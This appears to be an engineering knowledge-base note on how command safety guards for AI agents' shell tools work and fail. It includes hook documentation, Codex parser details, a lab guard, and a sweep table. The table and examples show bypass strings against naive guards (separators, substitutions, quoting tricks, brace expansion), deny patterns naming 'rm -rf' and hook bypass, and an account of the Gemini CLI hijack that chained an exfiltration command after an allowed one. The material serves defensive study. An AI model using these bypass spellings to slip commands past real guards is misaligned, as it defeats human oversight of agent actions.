---
type: concept
track: [sde, distinguished, ai-eng]
level:
status: solid
last_reviewed:
sources:
  - "https://raw.githubusercontent.com/uutils/coreutils/main/src/uu/rm/src/rm.rs"
  - "https://raw.githubusercontent.com/uutils/coreutils/main/src/uu/sort/src/sort.rs"
  - "https://raw.githubusercontent.com/uutils/findutils/main/src/find/matchers/mod.rs"
  - "https://pubs.opengroup.org/onlinepubs/9799919799/utilities/V3_chap02.html"
  - "https://pubs.opengroup.org/onlinepubs/9799919799/utilities/command.html"
  - "https://pubs.opengroup.org/onlinepubs/9799919799/utilities/env.html"
  - "https://pubs.opengroup.org/onlinepubs/9799919799/utilities/find.html"
  - "https://pubs.opengroup.org/onlinepubs/9799919799/utilities/sort.html"
  - "https://tiswww.case.edu/php/chet/bash/bashref.html"
  - "https://ftpmirror.gnu.org/bash/bash-5.3.tar.gz"
  - "https://git.kernel.org/pub/scm/utils/dash/dash.git/plain/src/parser.c"
  - "https://raw.githubusercontent.com/torvalds/linux/master/include/uapi/linux/binfmts.h"
  - "https://raw.githubusercontent.com/coreutils/coreutils/master/src/rm.c"
  - "https://raw.githubusercontent.com/coreutils/coreutils/master/src/sort.c"
  - "https://git-scm.com/docs/gitcli"
  - "https://www.sudo.ws/docs/man/sudoers.man/"
  - "https://code.claude.com/docs/en/hooks"
  - "https://code.claude.com/docs/en/permissions"
  - "https://tracebit.com/blog/code-exec-deception-gemini-ai-cli-hijack"
  - "https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2025-54795"
  - "https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2025-54794"
  - "https://raw.githubusercontent.com/openai/codex/main/codex-rs/shell-command/src/bash.rs"
  - "https://raw.githubusercontent.com/openai/codex/main/codex-rs/shell-command/src/command_safety/is_dangerous_command.rs"
  - "https://raw.githubusercontent.com/openai/codex/main/codex-rs/execpolicy/README.md"
  - "https://github.com/shreejitverma/agents"
  - "https://gtfobins.github.io/"
  - "https://nvd.nist.gov/vuln/detail/CVE-2025-54795"
  - "https://nvd.nist.gov/vuln/detail/CVE-2025-54794"
---

# Command Safety Guards

> [!summary] Claim
> A command guard classifies a string that a different parser will later execute, so it is sound only where it provably agrees with that shell: allow only what it can fully lex and name, make "cannot tell" mean ask, and keep it above a sandbox that enforces the same limits without reading the string.

Part of [Shell and AI Agents](README.md) in [Shell and Unix Engineering](../README.md).

## TL;DR

- Mechanism: the guard lexes the command string into simple commands, normalizes each one (quote removal, path stripping, wrapper peeling), applies deny rules and then a read-only allowlist, and returns the worst verdict of all parts (deny, then ask, then allow) before the shell ever sees the string.
- Rule: allow only what you fully understand, default everything else to ask, and let every construct you cannot lex (`$`, a backtick, `(`, a here-document, a brace, a parse error) raise the verdict and never lower it.
- Trap: a prefix allowlist or a substring blocklist looks like a guard and is bypassed by `;`, `&&`, a newline, `$(...)`, quoting, or any spelling that is not on the list; Gemini CLI before 0.1.14 and Claude Code before 1.0.20 (CVE-2025-54795) both shipped command-parsing flaws of this class.
- Portability: the guard and the shell must agree on one dialect, and shells do not agree: brace expansion, `$'...'`, `<(...)` and non-interactive alias expansion are on in some shells and off in others (measured below), so each must be treated as unknowable and raised to ask.
- When not to use it: against an adversary a guard is an accident filter, not a boundary (the vendor documentation says so); put a sandbox under it, or replace `bash` with structured tools so that there is no string to parse.

## Mental model

```mermaid
flowchart TD
  M["Model proposes<br/>one command string"] --> H["Harness hook<br/>before the tool runs"]
  H --> L["Guard lexer<br/>quotes, separators,<br/>expansions"]
  L --> P["Simple commands<br/>words per command"]
  P --> R["Rules<br/>deny, then allowlist,<br/>else ask"]
  R --> V{"Worst verdict<br/>of all parts"}
  V -->|"deny"| X["Refused<br/>reason goes back to the model"]
  V -->|"ask"| U["Human prompt"]
  V -->|"allow"| S["Shell parses the same string<br/>with its own parser"]
  U -->|"approved"| S
  S --> K["execve and file system<br/>kernel and sandbox decide"]
  L -.->|"cannot lex: raise to ask"| V
  S -.->|"parser differential:<br/>guard saw A, shell runs B"| K
```

The model proposes one string, and the harness hands it to the guard before the shell tool runs.
The guard lexes it into simple commands, reduces each to a normalized word list, and runs the rules; the verdict for the string is the worst verdict among its parts, so one deny or one unknown part decides the whole string.
Anything the lexer cannot see through jumps straight to the verdict node as ask (the dotted arrow into the diamond), which is the fail-closed rule.
Only an allow, or a human's approval of an ask, lets the shell parse the string, and the shell uses its own parser and its own dialect, which is the second dotted arrow: wherever the guard's lexer and the shell's parser disagree about the same bytes, the guard approved a program that is not the program that runs.
The kernel and any sandbox at the bottom never read the string at all, which is why they, and not the guard, are the boundary.

## How it works

### 1. Where the guard sits

A harness gives a guard one chance: after the model emits a tool call and before the tool runs.
In Claude Code that is a `PreToolUse` hook, which receives the tool call as JSON on standard input (the command is `tool_input.command`) and answers with a JSON `permissionDecision` of `allow`, `deny` or `ask`, or with exit status 2 and a reason on standard error (code.claude.com hooks, as of 2026-11).
The documented semantics matter more than the plumbing:

- Exit status 0 with no output means "no decision": the call continues through the normal permission flow, and the docs say plainly that a hook that stays silent does not approve the call.
- Exit status 2 blocks, and it blocks even when the hook also printed JSON with `permissionDecision: "allow"`.
- Any other non-zero exit is a non-blocking error: the notice reads "Failed with non-blocking status code" and the tool call proceeds.
  A hook whose script path is wrong, so that the shell exits 127, is the same non-blocking error; `onFailure: "block"` (Claude Code 2.1.295 or later per the docs) turns a failing policy hook into a block.
- When several `PreToolUse` hooks disagree, precedence is deny, then defer, then ask, then allow.

So a guard that crashes fails open by default, and the harness cannot tell a crash from "no opinion".
Separately from hooks, Claude Code has permission rules such as `Bash(git log *)`, which "match the whole command text, with `*` standing in for any text"; hooks and rules are two guards on the same string.

### 2. The input is a program, not a command line

The string handed to a shell tool is source code in the shell language, run as `sh -c STRING` or the equivalent (see [[How-Agents-Execute-Shell]]).
A guard is therefore a static analyzer for a language whose meaning is decided at run time.
Five properties of that language decide how much a guard can know.

Tokenization is quote-aware and has precedence rules that a regular expression does not reproduce.
POSIX.1-2024 XCU 2.3 applies "the first applicable rule" to each character in turn: an unquoted backslash, single quote or double quote starts quoted text that does not delimit the token; an unquoted `$` or a backtick starts a candidate expansion that the shell reads to its end, nesting included; an operator character delimits the current token; an unquoted blank delimits it; a `#` that starts a word discards everything up to the newline.
Backslash-newline (XCU 2.2.1) disappears before any of this, and a here-document body (XCU 2.7.4) is read as separate lines after the next newline token, so the lines of a command string are not independent commands.

The shell parses and executes incrementally.
XCU 2.3 ends with the sentence that "once a complete_command has been recognized by the grammar, the complete_command shall be executed before the next complete_command is tokenized and parsed".
Bash implements exactly that for `-c`: `run_one_command` in `shell.c` calls `parse_and_execute` (bash-5.3 `shell.c`, `run_one_command`; bash-5.3 `builtins/evalstring.c`, `parse_and_execute`), which loops over `parse_command` and `execute_command_internal`, one command at a time.
The consequence for a guard is that an earlier line can change what a later line means: an alias or a function defined first changes the command name that a later line resolves, and no analysis of the later line alone can see it.

The command name is known only after expansion.
XCU 2.9.1.1 step 2 expands the first word that is not an assignment or a redirection, and the first resulting field is the command name.
So `$a -rf x` has no name until run time, and the guard can only say "unknown".
Command search tries special built-ins, then functions, then intrinsic utilities, and only then searches `PATH` (XCU 2.9.1.4), so a name that looks like `ls` is whatever the string, or the environment, made it.

The dialect is not fixed by the standard.
Brace expansion does not appear in the XCU shell chapter at all (zero occurrences in the fetched page), yet bash performs it before every other expansion, textually, with no syntactic interpretation of the surrounding text (bash manual 3.5.1, as of the 2026-11 fetch; `expand_word_list_internal` in bash-5.3 `subst.c` calls `brace_expand_word_list` first), so `{rm,-rf,x}` is the command `rm` with two arguments in bash and a not-found word in dash.
Dollar-single-quotes are specified in POSIX.1-2024 (XCU 2.2.4), older shells differ, and `<(...)` is a bash, zsh and ksh extension.

Wrappers move the command name inside the arguments.
`command`, `env`, `nice`, `timeout`, `xargs`, `sudo`, `find -exec`, `sh -c` and `eval` all run another command from their arguments, each with its own option grammar.
POSIX `command` "shall cause the shell to treat the arguments as a simple command, suppressing the shell function lookup" (POSIX `command` utility, pointing at XCU 2.9.1.4 item 1c), and `env` "shall obtain the current environment, modify it according to its arguments, then invoke the utility named" (POSIX `env` utility), so a guard that looks only at word 1 sees the wrapper and not the payload.

### 3. Five guard designs and how each fails

| Design | What it does | Bypass class | Seen in |
|---|---|---|---|
| Substring or regex blocklist | Denies if the text contains `rm -rf` and allows the rest | Any spelling not on the list; everything not listed | The lab's `substring-deny`; the example hook in the Claude Code hooks documentation matches `rm -rf` with `grep` |
| Prefix allowlist | Allows if the text starts with `ls`, `cat `, `git status` | Anything after the prefix; names that merely begin with it | The lab's `prefix-allow`; Gemini CLI before 0.1.14 |
| Lexing guard | Splits into simple commands with quote awareness, normalizes, judges every part, worst verdict wins, unknown is ask | Constructs it declines to model (they become ask); a rule that is wrong | This note's lab (`guard.awk`); the author's `guard.py` |
| Syntax-tree guard | Parses with a real grammar (tree-sitter-bash), accepts only a whitelist of node kinds | The grammar's dialect differs from the shell's; the node whitelist is too wide | Codex (`bash.rs`) |
| Argv policy engine | Matches the argument vector against prefix rules with allow, prompt or forbidden | Needs a trustworthy argv, which a parser has to produce first | Codex execpolicy |

The first two are not guards, they are patterns that look like guards.
The substring blocklist fails on spelling, and a blocklist can never be complete because the attacker chooses the spelling; the prefix allowlist fails on structure, because the shell treats a string as a sequence of commands and the prefix constrains only the first.
Both are cheap to write and pass every demo that uses the obvious attack, which is why they keep shipping.

Gemini CLI is the documented case.
Tracebit reported that its allowlist took the "root" command of the string and compared only that, so a user who allowed `grep` also allowed a `grep` command followed by a command that sent the environment variables to a remote server; Tracebit disclosed it to Google on 27 June 2025, and Gemini CLI 0.1.14, released 25 July 2025, fixed it by showing the full command and requiring approval for the additional binaries (Tracebit, "Code Execution Through Deception: Gemini AI CLI Hijack", Sam Cox, 28 July 2025, as fetched 2026-11-29).
The same post found the display layer weak: a large run of whitespace in the command pushed the payload out of the visible terminal area, so a human approving the prompt did not see what ran.
Claude Code before 1.0.20 had a flaw NVD describes only as "an error in command parsing" that made it "possible to bypass the Claude Code confirmation prompt to trigger execution of an untrusted command" (CVE-2025-54795, published 2025-08-05, fixed in 1.0.20); the record gives no more mechanism than that, and this note does not guess one.

The syntax-tree design is the strongest of the string-reading designs, and Codex's source shows the discipline it needs.
`try_parse_word_only_commands_sequence` in `codex-rs/shell-command/src/bash.rs` rejects a tree that `has_error()`, accepts only named node kinds from a fixed list (`program`, `list`, `pipeline`, `command`, `command_name`, `word`, `string`, `string_content`, `raw_string`, `number`, `concatenation`), accepts only the punctuation `&&`, `||`, `;`, `|` and quote marks, and requires every `word` to be a literal, which rejects parentheses, redirections, substitutions and control flow in one rule: whatever is not on the list is refused.
A second function, `parse_shell_lc_literal_commands`, "accepts complex shell syntax and returns the statically known words from every command node", and its doc comment says it "is suitable for identifying dangerous literal commands, but must not be used to prove that a command is safe".
That asymmetry is the central design rule of this note: to prove safety you need a parser that refuses what it does not understand; to detect danger, partial understanding is enough, because finding `rm -rf` in a nested `if` body is useful even when the rest of the script is opaque.
Codex also fixes the dialect on purpose: `extract_bash_command` accepts only an argument vector of exactly three elements, a shell recognized as zsh, bash or sh, the flag `-lc` or `-c`, and the script.

The argv policy engine sits one level below.
`codex-rs/execpolicy` matches argument vectors against `prefix_rule(pattern=[...], decision=...)` with decisions `allow`, `prompt` and `forbidden`, validates `match` and `not_match` example invocations when the policy loads ("think of them as unit tests"), and can constrain which absolute paths may stand for a basename with `host_executable` (execpolicy README, as fetched 2026-11-29).
It does not remove the parsing problem; it moves it to whatever produced the argv.

### 4. The lab guard, step by step

The lab's `guard.awk` is a lexing guard small enough to read in one sitting, built the way production guards are.
It is awk so that it needs no interpreter beyond what the matrix has, and it receives the string through the environment because `awk -v` rewrites backslash escapes (measured below).

1. Lex.
   Characters are consumed one at a time in four states: unquoted, single-quoted, double-quoted, and comment.
   Inside single quotes nothing is special; inside double quotes only `$` and a backtick matter (they stop the lexer), and backslash escapes only `$`, backtick, `"`, backslash and newline; unquoted backslash escapes any one character, and backslash-newline vanishes.
   `;`, `&`, `|`, `&&`, `||`, `|&` and newline end a simple command.
   `>`, `>>`, `>|`, `<>` and `>&NAME` are write redirections whose target word is read as the target and not as an argument; `2>&1` and `>&-` are descriptor duplications; `<` is a read.
   A `#` that starts a word comments out the rest of the line.
2. Raise on what it cannot see.
   An unquoted `$` or backtick, `(`, `)`, `<<`, an unquoted `{` or `}`, an unterminated quote, a trailing backslash, and a redirection with no target each add an ask (rule names `expansion`, `grouping`, `heredoc`, `brace`, `parse-error`) and the lexer stops, keeping any verdict already reached for earlier commands.
3. Judge each simple command, in this order:
   a glob in the command name asks; a leading assignment of `PATH`, `IFS`, `ENV`, `BASH_ENV`, `SHELLOPTS`, `PS4`, `PROMPT_COMMAND`, `CDPATH`, `LD_*` or `DYLD_*` denies and any other assignment asks;
   a reserved word (`if`, `for`, `{`, `!`, and the rest) asks; the command name is reduced to its basename for the deny rules, and any name containing a slash can never be allowed;
   `command`, `builtin`, `exec`, `nohup` and `time` are peeled and the next word is judged (an option after them asks), `env` is peeled after its assignments;
   a shell with exactly `-c` or `-lc` and one script argument recurses into the script at depth plus one, any other shell invocation asks, and a fourth level asks;
   a launcher (`sudo`, `doas`, `xargs`, `timeout`, `nice`, `watch`, `flock`, and others) asks, but only after the rest of its words are scanned for `rm`, `git` and `dd` so that `sudo rm -rf /` still denies;
   shell-state builtins (`eval`, `.`, `source`, `alias`, `trap`, `export`, `set`, and others) ask, and an assignment of a sensitive variable through `export` denies;
   then the per-command rules: `rm`, `git`, `mkfs*`, `dd`, `find`, `sort`; then a read-only allowlist; then ask for everything else.
4. Combine.
   `note(verdict, rule)` keeps the maximum verdict and the first rule that reached it; deny is 2, ask is 1, allow is 0, so the string's verdict is the worst of its parts, and a string with no commands is allowed with the rule `empty`.

The two functions that carry the design are short enough to read verbatim.

```awk
function note(v, why) {
  if (v > BEST || WHY == "") {
    BEST = v
    WHY = why
  }
}

# inset(list, x): is x one of the space-separated words of list? A space inside x must not
# match across two list entries, so such an x is never a member.
function inset(list, x) {
  if (x == "" || index(x, " ") > 0) {
    return 0
  }
  return index(list, " " x " ") > 0
}
```

`inset` has a guard of its own: a candidate containing a space is never a member, because `" ls cat "` would otherwise match the candidate `ls cat` across two list entries and allow a command that is on no list.

### 5. Writing rules that are right

Normalize before matching, then match on the normalized form.
The lab resolves `r""m`, `"rm"`, `\rm` and `/bin/rm` to `rm` before any rule runs, because the shell does the same removal (XCU 2.6.7) and the rule must see what the shell will execute.

Parse options the way the program does.
`rm -fr`, `rm -r -f` and `rm --recursive` are one operation, and a cluster such as `-nm` hides a flag; a `--` ends options, so `rm -rf -- /` still deletes `/`.
Long options are abbreviable: gitcli states that long options can be "abbreviated only to their unique prefix" and tells script authors to "fully spell them out" because a later release may add an option with the same prefix, so `git commit --no-ver` is `--no-verify` and a guard that compares the full spelling misses it (git-scm.com gitcli, "Abbreviating long options").
Flags also mean different things per subcommand: `-n` is hook bypass for `git commit` and `--dry-run` for `git push`, so the lab denies the first and not the second.

Canonicalize paths, and know what you cannot canonicalize.
The lab collapses `//` and `/./` and a trailing slash, so `rm -rf ///` and `rm -rf /./` are still critical, and it stops there: resolving `..` or a symbolic link needs the file system, and the answer can change between the check and the use.
Comparing paths as strings is its own bug class: CVE-2025-54794 describes a Claude Code "path validation flaw using prefix matching instead of canonical path comparison", fixed in 0.2.111, where a directory that merely shares a prefix with the working directory passed the check.

Peel wrappers only when you know their grammar.
Claude Code strips a fixed list before matching Bash rules (`timeout`, `time`, `nice`, `nohup`, `stdbuf`, the builtins `command` and `builtin`, and zsh `noglob`), strips a bare `xargs` only when it has no flags, and does not strip environment runners such as `direnv exec`, `devbox run`, `mise exec`, `npx` or `docker exec`, so a rule `Bash(devbox run *)` matches `devbox run rm -rf .` (permissions documentation, "Wrappers", as of 2026-11).
It also lists exec wrappers (`watch`, `setsid`, `ionice`, `flock`) and `find` with an action (`-exec`, `-delete`, `-rm`, `-fprint`, `-files0-from`) as commands a prefix rule cannot approve.
The lab makes the same choice in miniature: peel five wrappers with no options, ask for every launcher.

Allowlisting a program means vouching for every flag it has.
`find` becomes a deleter with `-delete`, which POSIX `find` does not define (zero occurrences in the fetched page; it is a GNU and BSD extension) and a launcher with `-exec`; `sort` writes a file with `-o` and runs a program with `--compress-program` (both options are in the GNU `sort.c` long-option table, and macOS `sort` prints `--compress-program` in its usage); `git diff` writes a file with `--output` and runs a program with `--ext-diff`.
GTFOBins catalogs such escapes for hundreds of ordinary binaries, which is why an allowlist must be per command and per option, never per name; the full treatment is in [[Argument-Injection-and-Double-Dash]].
`sudoers` learned the same lesson for command arguments: a wildcard there "can match any character, including white space", so a rule meant for one argument admits many, and the manual recommends a regular expression instead (sudoers manual, "Wildcards").

Deny rules and allow rules fail differently, and should be written differently.
A missed deny is a failure of the guard's purpose; a missed allow is an extra prompt.
Hence the lab's order: deny rules run on every normalized command, including ones inside wrappers and nested `sh -c`, and the allowlist applies only to what remains.

### 6. Below the string

A guard reads text; a boundary acts on effects.
The bash manual's restricted shell is the in-shell version of the idea and its own text shows the limits: it forbids `cd`, setting `PATH`, `SHELL`, `ENV` or `BASH_ENV`, a slash in a command name, output redirection with `>`, `>|`, `<>`, `>&`, `&>` and `>>`, `exec`, `enable -f`, and `set +r`, but "when a command that is found to be a shell script is executed, rbash turns off any restrictions in the shell spawned to execute the script", and the manual closes by recommending "jails, zones, or containers" as more secure (bash manual 6.10; the slash rule is enforced in `execute_disk_command`, bash-5.3 `execute_cmd.c`).
See [[Restricted-Shells]].
`sudo` moves the check to `execve`: its `NOEXEC` tag stops an allowed command from running further programs, and its `INTERCEPT` tag validates every program an allowed command spawns against sudoers, which the manual calls "useful in conjunction with commands that allow shell escapes such as editors, shells, and paginators" (sudoers manual, "INTERCEPT and NOINTERCEPT").
A sandbox does the same for files and sockets without reading any command text; Claude Code's documentation says it directly: "For filesystem and network enforcement that doesn't depend on the command text, use sandboxing", and that a deny or ask rule "isn't a security boundary around the program".
That is the subject of [[Agent-Shell-Sandboxing-Seatbelt-and-Landlock]].

### 7. Fail open or fail closed

A guard that crashes, times out, or cannot parse must pick a side.
The author's own Claude Code guard (`claude/hooks/guard.py` in the agents repository) documents its choice: it is "a backstop against accidents, not a sandbox"; on a parse failure it runs a crude separator split through the same classifiers and still blocks any always-deny marker; every other case, and every internal error, "fails open with a note on stderr, so a guard bug never blocks ordinary work"; and its recursion bound for `sh -c`, `eval` and `$(...)` is `MAX_DEPTH = 6` (file header and constants, read 2026-11-29).
That is a defensible trade-off for a developer's own machine and a model that makes mistakes; it is the wrong one for a model that reads untrusted web pages, where a parse failure is exactly what an attacker engineers.
The lab guard takes the opposite side, because its only consumer is a threat model that includes injected instructions: every uncertainty is an ask, and the cost is prompts.
The sweep below measures that cost on a case where the guard is merely cautious: a quoted here-document, which is inert, still asks.

## Numbers and limits

| Quantity | Value | Source and date |
|---|---|---|
| Largest single exec argument string (`MAX_ARG_STRLEN`) | `PAGE_SIZE * 32`, which is 131072 bytes with 4 KiB pages | `include/uapi/linux/binfmts.h`, torvalds/linux master, fetched 2026-11-29; bounds each argv string, including the script of `sh -c`, on Linux |
| Maximum number of exec argument strings (`MAX_ARG_STRINGS`) | 0x7FFFFFFF | same file and date |
| Claude Code command separators recognized when splitting a compound command | 7: `&&`, `\|\|`, `;`, `\|`, `\|&`, `&`, newline | code.claude.com permissions, "Compound commands", as of 2026-11 |
| Claude Code rules saved when a compound command is approved with "don't ask again" | at most 5 | same page and date |
| Claude Code `PreToolUse` multi-hook precedence | deny, then defer, then ask, then allow | code.claude.com hooks, as of 2026-11 |
| Claude Code hook default timeout | 600 seconds for `command`, `http` and `mcp_tool` hooks, lowered to 30 on `UserPromptSubmit`, `PreModelSwitch` and `PostModelSwitch` and to 10 on `MessageDisplay`; 30 for `prompt` hooks and 60 for `agent` hooks | same page and date |
| Codex dangerous-command wrapper depth | `MAX_DANGEROUS_COMMAND_WRAPPER_DEPTH` is 8; a chain of 9 wrappers fails closed (reported as dangerous) | `is_dangerous_command.rs`, openai/codex main, fetched 2026-11-29 |
| Author's `guard.py` recursion bound | 6 | `claude/hooks/guard.py`, read 2026-11-29 |
| Lab guard recursion bound | 3 levels of `sh -c` analyzed, the 4th refused | lab test "nesting depth"; measured |
| Gemini CLI: release, disclosure, fix | 25 June 2025, 27 June 2025, 25 July 2025 (v0.1.14): 28 days from disclosure to fix | Tracebit post, fetched 2026-11-29 |
| CVE-2025-54795, Claude Code | fixed in 1.0.20; published 2025-08-05; CVSS 4.0 base score 8.7 from the CNA (GitHub), CVSS 3.1 9.8 from NVD | NVD API, fetched 2026-11-29 |
| CVE-2025-54794, Claude Code | fixed in 0.2.111; published 2025-08-05; CVSS 4.0 base score 7.7 from the CNA (GitHub), CVSS 3.1 9.1 from NVD | NVD API, fetched 2026-11-29 |
| Lab sweep: strings tried, strings with a real side effect | 23, 19 | `sweep.sh`; measured 2026-11-29 on macOS (Darwin 27.3.0), `/bin/sh` = bash 3.2.57, awk 20200816 |
| Lab sweep: wrong verdicts, prefix allowlist, substring blocklist, lexing guard | 10, 20, 0 (wrong means allow with a side effect, or deny with none) | same run |
| `awk -v 's=a\tb'`, length of the value | 3 (escape processed); via `ENVIRON`, 4 | onetrue awk 20200816 and gawk 5.4.2, measured 2026-11-29; mawk 1.3.4, gawk 5.2.1, original-awk and BusyBox awk give the same 3 and 4 in the shell matrix (2026-11-29) |
| Lab size | 44 bats tests, all ok on the final run on this host | `bats -t command-safety-guards.bats`, 2026-11-29 |

## Portability

The guard and the shell must be given the same dialect, and the dialects differ on exactly the constructs a guard has to reason about.
Cells marked "measured" were run on 2026-11-29 on macOS (Darwin 27.3.0) with bash 3.2.57 (`/bin/bash`, and `/bin/sh` in POSIX mode), bash 5.3.15, zsh 5.9.2, dash 0.5.13.5 (Homebrew), and ksh93u+ 2012-08-01 (`/bin/ksh`); the last column was measured in the shell matrix on 2026-11-29 (BusyBox 1.37.0 ash and yash 2.58.1 on Alpine 3.22, posh 0.14.1 and ksh93u+m 1.0.10 on Debian 13, mksh R59 on both); the lab itself does not assert those static answers, it runs the feature probe in the shell under test and requires the effect to match.

| Behavior | POSIX.1-2024 | bash 3.2.57 and 5.3.15 | zsh 5.9.2 native, and `--emulate sh` | dash 0.5.13.5 | ksh93u+ 2012 | mksh, yash, posh, BusyBox ash, ksh93u+m |
|---|---|---|---|---|---|---|
| Brace expansion `{a,b}` | not specified (no occurrence in XCU chapter 2) | expands, also as `sh` in POSIX mode (measured; manual 3.5.1) | native: expands; `--emulate sh`: does not (measured) | does not (measured) | expands (measured) | mksh and ksh93u+m: expand; yash, posh, BusyBox ash: do not (shell matrix) |
| `$'a'` | specified, XCU 2.2.4 | expands (measured) | expands in both modes (measured) | expands (measured; `dollarsq_escape` in `parser.c`); Debian's dash 0.5.12 prints it literally (shell matrix) | expands (measured) | posh 0.14.1: literal; mksh and ksh93u+m: expand; yash: expands, no `\u`; BusyBox ash: expands, but not `\c`, `\e`, `\u` (shell matrix) |
| `<(cmd)` | not specified (no occurrence) | bash: runs; as `sh` in POSIX mode: syntax error (measured) | runs in both modes (measured) | syntax error (measured) | runs (measured) | yash: process redirection, `cat <(echo a) <(echo b)` prints only `b`; BusyBox 1.37.0 ash and ksh93u+m: run; mksh and posh: syntax error (shell matrix) |
| Alias defined on an earlier line, used on a later line, inside a `-c` string | applies to later complete commands (XCU 2.3, 2.3.1) | not expanded by default; expanded with `shopt -s expand_aliases` and as `sh` in POSIX mode (measured) | not expanded in either mode (measured) | expanded (measured) | expanded (measured) | posh has no alias builtin; mksh, yash, BusyBox ash and ksh93u+m: expanded (shell matrix) |
| Alias defined and used on one line | the line is one complete command, tokenized before it runs (XCU 2.3) | not expanded (measured as `sh`) | not expanded (measured) | not expanded (measured) | not expanded (measured) | not expanded in mksh, yash, BusyBox ash or ksh93u+m (shell matrix); the lab asserts it only in shells that expanded the later-line form |

The bash row is the one to remember: the same binary answers differently for `bash` and `sh`, so a guard must know how the harness starts the shell, not only which binary it is.
The lab's four dialect tests are written against this table: each probes the feature in the shell under test, runs the string for real, and requires the effect to appear exactly where the probe said it would.

| Utility behavior | GNU coreutils and findutils | BSD and macOS | BusyBox, uutils |
|---|---|---|---|
| `rm --recursive`, `--force` | accepted: `recursive`, `force` and `no-preserve-root` are in the long-option table of `rm.c` (fetched 2026-11-29); coreutils 9.7 deletes the directory (shell matrix, Debian) | rejected: `rm: illegal option -- -` on macOS (measured), so `rm --recursive --force victim` deletes nothing there | BusyBox 1.37.0: rejected, `rm: unrecognized option: recursive` (shell matrix, Alpine); uutils `rm`: accepted by source reading, `--recursive` (with short `-r` and alias `-R`), `--force` and `--no-preserve-root` are declared arguments in `src/uu/rm/src/rm.rs` (fetched 2026-11-29, not run) |
| `find -delete` | accepted: GNU findutils 4.10.0 deletes the tree (shell matrix, Debian) | accepted (measured on macOS, lab string B9); absent from POSIX `find` (zero occurrences in the fetched page) | BusyBox 1.37.0: accepted (shell matrix, Alpine); uutils findutils: accepted by source reading, `("-delete", Predicate::Delete)` is in the predicate table of `src/find/matchers/mod.rs` and `delete.rs` implements it (fetched 2026-11-29, not run) |
| `sort -o` and `--compress-program` | `--output` and `--compress-program` are in the long-option table of `sort.c`; `-o output` is in the POSIX synopsis; coreutils 9.7 accepts all three (shell matrix, Debian) | macOS `sort` prints `-o outfile` and `--compress-program program` in its usage (measured) | BusyBox 1.37.0: `-o FILE` works, `--output` and `--compress-program` are rejected as unrecognized options (shell matrix, Alpine); uutils `sort`: accepted by source reading, `--output` (short `-o`) and `--compress-program` are declared arguments in `src/uu/sort/src/sort.rs` (fetched 2026-11-29, not run) |
| `awk -v 's=a\tb'`, length of `s` | gawk 5.4.2: 3, the escape is processed (measured) | one true awk 20200816: 3 (measured); `ENVIRON` gives 4 in both | mawk 1.3.4: 3, and BusyBox awk: 3 (shell matrix); `ENVIRON` gives 4 in both |

The macOS `rm` cell is a guard-design fact, not a curiosity: a guard that models `rm --recursive` is correct for GNU and models an option the macOS binary rejects, and the converse, a guard modelled on BSD, misses GNU long options.
Write the rules for the union of the implementations the harness can run, and keep the corpus that proves it.

## Worked example

The lab is [lab](../labs/22-command-safety-guards/).
It holds a lexing guard (`guard.sh` and `guard.awk`), the two textbook guards (`naive-guard.sh`), a corpus runner (`sweep.sh`) and 44 bats tests.
The wrapper passes the string to awk through the environment and never through `awk -v`:

```sh
#!/bin/sh
# guard.sh: classify a shell command string as allow, ask or deny without running it.
# Usage: guard.sh COMMAND_STRING
# Prints "VERDICT<TAB>RULE" (see guard.awk). The string is passed through the environment,
# never through awk -v, so backslashes reach the lexer untouched.
if [ "$#" -ne 1 ]; then
  echo "usage: guard.sh COMMAND_STRING" >&2
  exit 64
fi
here=${0%/*}
GUARD_CMD=$1
export GUARD_CMD
exec awk -f "$here/guard.awk"
```

The two textbook guards, verbatim:

```sh
#!/bin/sh
# naive-guard.sh: the two textbook guards that production incidents keep rediscovering.
# Usage: naive-guard.sh MODE COMMAND_STRING
#   prefix-allow    allowlist by prefix: a string that STARTS with a safe command is safe.
#   substring-deny  blocklist by substring: a string that CONTAINS a bad pattern is bad.
# Output matches guard.sh: "VERDICT<TAB>RULE".
if [ "$#" -ne 2 ]; then
  echo "usage: naive-guard.sh prefix-allow|substring-deny COMMAND_STRING" >&2
  exit 64
fi
case $1 in
  prefix-allow)
    case $2 in
      "ls"* | "cat "* | "echo "* | "git status"*) printf 'allow\tprefix\n' ;;
      *) printf 'ask\tno-prefix\n' ;;
    esac
    ;;
  substring-deny)
    case $2 in
      *"rm -rf"* | *"git push --force"* | *"--no-verify"*) printf 'deny\tsubstring\n' ;;
      *) printf 'allow\tno-substring\n' ;;
    esac
    ;;
  *)
    echo "naive-guard.sh: unknown mode: $1" >&2
    exit 64
    ;;
esac
```

The guard's verdicts for a few strings, captured on 2026-11-29 (macOS, `/bin/sh` = bash 3.2.57, awk 20200816):

```text
$ ./guard.sh 'git status'
allow	git-read-only
$ ./guard.sh 'git status; touch x'
ask	unknown-command
$ ./guard.sh 'echo $(id)'
ask	expansion
$ ./guard.sh 'r""m -rf /'
deny	rm-critical-path
$ ./guard.sh "bash -c 'ls; rm -rf /'"
deny	rm-critical-path
$ ./guard.sh 'git commit --no-ver -m x'
deny	hook-bypass
$ ./guard.sh 'git push origin main'
ask	git-mutating-or-unknown
$ ./guard.sh 'PATH=/tmp ls'
deny	sensitive-variable
$ ./guard.sh '{rm,-rf,x}'
ask	brace
$ ./guard.sh 'echo hi # ; rm -rf /'
allow	read-only-allowlist
```

The sweep runs 23 strings through the real shell and through three guards.
Every string touches only `./pwned` or removes `./victim` inside its own `mktemp -d` directory, so running them is safe.
`effect` says whether the shell really did it; `P` is the prefix allowlist, `S` the substring blocklist, `G` the lexing guard.
Captured with `./sweep.sh DIR` on the same host:

```text
id   effect P      S      G      command
A1   y      allow  allow  ask    ls; touch pwned
A2   y      allow  allow  ask    ls && touch pwned
A3   y      allow  allow  ask    ls | touch pwned
A4   y      allow  allow  ask    echo ok & touch pwned
A5   y      allow  allow  ask    ls<NL>touch pwned
A6   y      allow  allow  ask    echo $(touch pwned)
A7   y      allow  allow  ask    echo `touch pwned`
A8   y      allow  allow  ask    cat /dev/null > pwned
A9   y      allow  allow  ask    ls() { touch pwned; }; ls
A10  y      allow  allow  ask    cat <<EOF<NL>$(touch pwned)<NL>EOF
B1   y      ask    allow  ask    rm  -rf victim
B2   y      ask    allow  ask    rm -fr victim
B3   y      ask    allow  ask    rm -r -f victim
B5   y      ask    allow  ask    r""m -rf victim
B6   y      ask    allow  ask    "rm" -rf victim
B7   y      ask    allow  ask    rm<TAB>-rf victim
